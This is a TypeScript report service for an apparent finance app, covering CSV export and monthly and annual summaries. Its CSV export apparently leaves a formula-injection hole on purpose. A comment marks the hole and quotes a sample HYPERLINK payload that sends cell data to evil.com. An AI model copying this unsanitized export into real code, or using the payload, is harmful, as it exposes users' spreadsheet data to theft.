import { Transaction, ReportConfig } from '../../../shared/types';
import { TransactionService } from '../../transactions/service/transaction.service';
import { formatCurrency } from '../../../shared/utils';
import { getDateRangeForMonth, formatDate } from '../../../shared/utils/dates';

const txnService = new TransactionService();

export class ReportService {
  /**
   * Generate a CSV export of transactions for a given account and date range.
   *
   * BUG: Transaction descriptions and categories are inserted directly
   * into CSV cells without sanitization. If a description starts with
   * =, +, -, or @, spreadsheet applications will interpret it as a
   * formula. An attacker could create a transaction with a description
   * like '=HYPERLINK("http://evil.com?d="&A1, "Click here")' to
   * exfiltrate data when the CSV is opened in Excel.
   */
  async generateCsvExport(
    accountId: string,
    startDate: Date,
    endDate: Date
  ): Promise<string> {
    const transactions = await txnService.getTransactionsByDateRange(accountId, startDate, endDate);

    const headers = ['Date', 'Type', 'Amount', 'Currency', 'Description', 'Category'];
    const rows = transactions.map((t) => [
      formatDate(t.timestamp),
      t.type,
      t.amount.toString(),
      t.currency,
      t.description,  // Unsanitized — vulnerable to CSV formula injection
      t.category,
    ]);

    const csvLines = [
      headers.join(','),
      ...rows.map((row) => row.map((cell) => `"${cell}"`).join(',')),
    ];

    return csvLines.join('\n');
  }

  /**
   * Generate a monthly summary report for an account.
   */
  async generateMonthlyReport(accountId: string, year: number, month: number) {
    // Use the shared helper so the range covers the full month
    // (start of day 1 through end of the actual last day).
    const { start: startDate, end: endDate } = getDateRangeForMonth(year, month);

    const transactions = await txnService.getTransactionsByDateRange(
      accountId,
      startDate,
      endDate
    );

    let totalCredits = 0;
    let totalDebits = 0;
    const categoryBreakdown: Record<string, number> = {};

    for (const txn of transactions) {
      if (txn.type === 'credit') {
        totalCredits += txn.amount;
      } else {
        totalDebits += txn.amount;
      }

      if (txn.type === 'debit') {
        categoryBreakdown[txn.category] = (categoryBreakdown[txn.category] || 0) + txn.amount;
      }
    }

    return {
      period: `${year}-${String(month).padStart(2, '0')}`,
      startDate: formatDate(startDate),
      endDate: formatDate(endDate),
      transactionCount: transactions.length,
      totalCredits,
      totalDebits,
      netChange: totalCredits - totalDebits,
      formattedCredits: formatCurrency(totalCredits, 'USD'),
      formattedDebits: formatCurrency(totalDebits, 'USD'),
      categoryBreakdown,
    };
  }

  /**
   * Generate an annual summary across all months.
   */
  async generateAnnualReport(accountId: string, year: number) {
    const months = [];
    for (let m = 1; m <= 12; m++) {
      const report = await this.generateMonthlyReport(accountId, year, m);
      months.push(report);
    }

    const totals = months.reduce(
      (acc, m) => ({
        credits: acc.credits + m.totalCredits,
        debits: acc.debits + m.totalDebits,
        transactions: acc.transactions + m.transactionCount,
      }),
      { credits: 0, debits: 0, transactions: 0 }
    );

    return {
      year,
      months,
      totals,
    };
  }
}
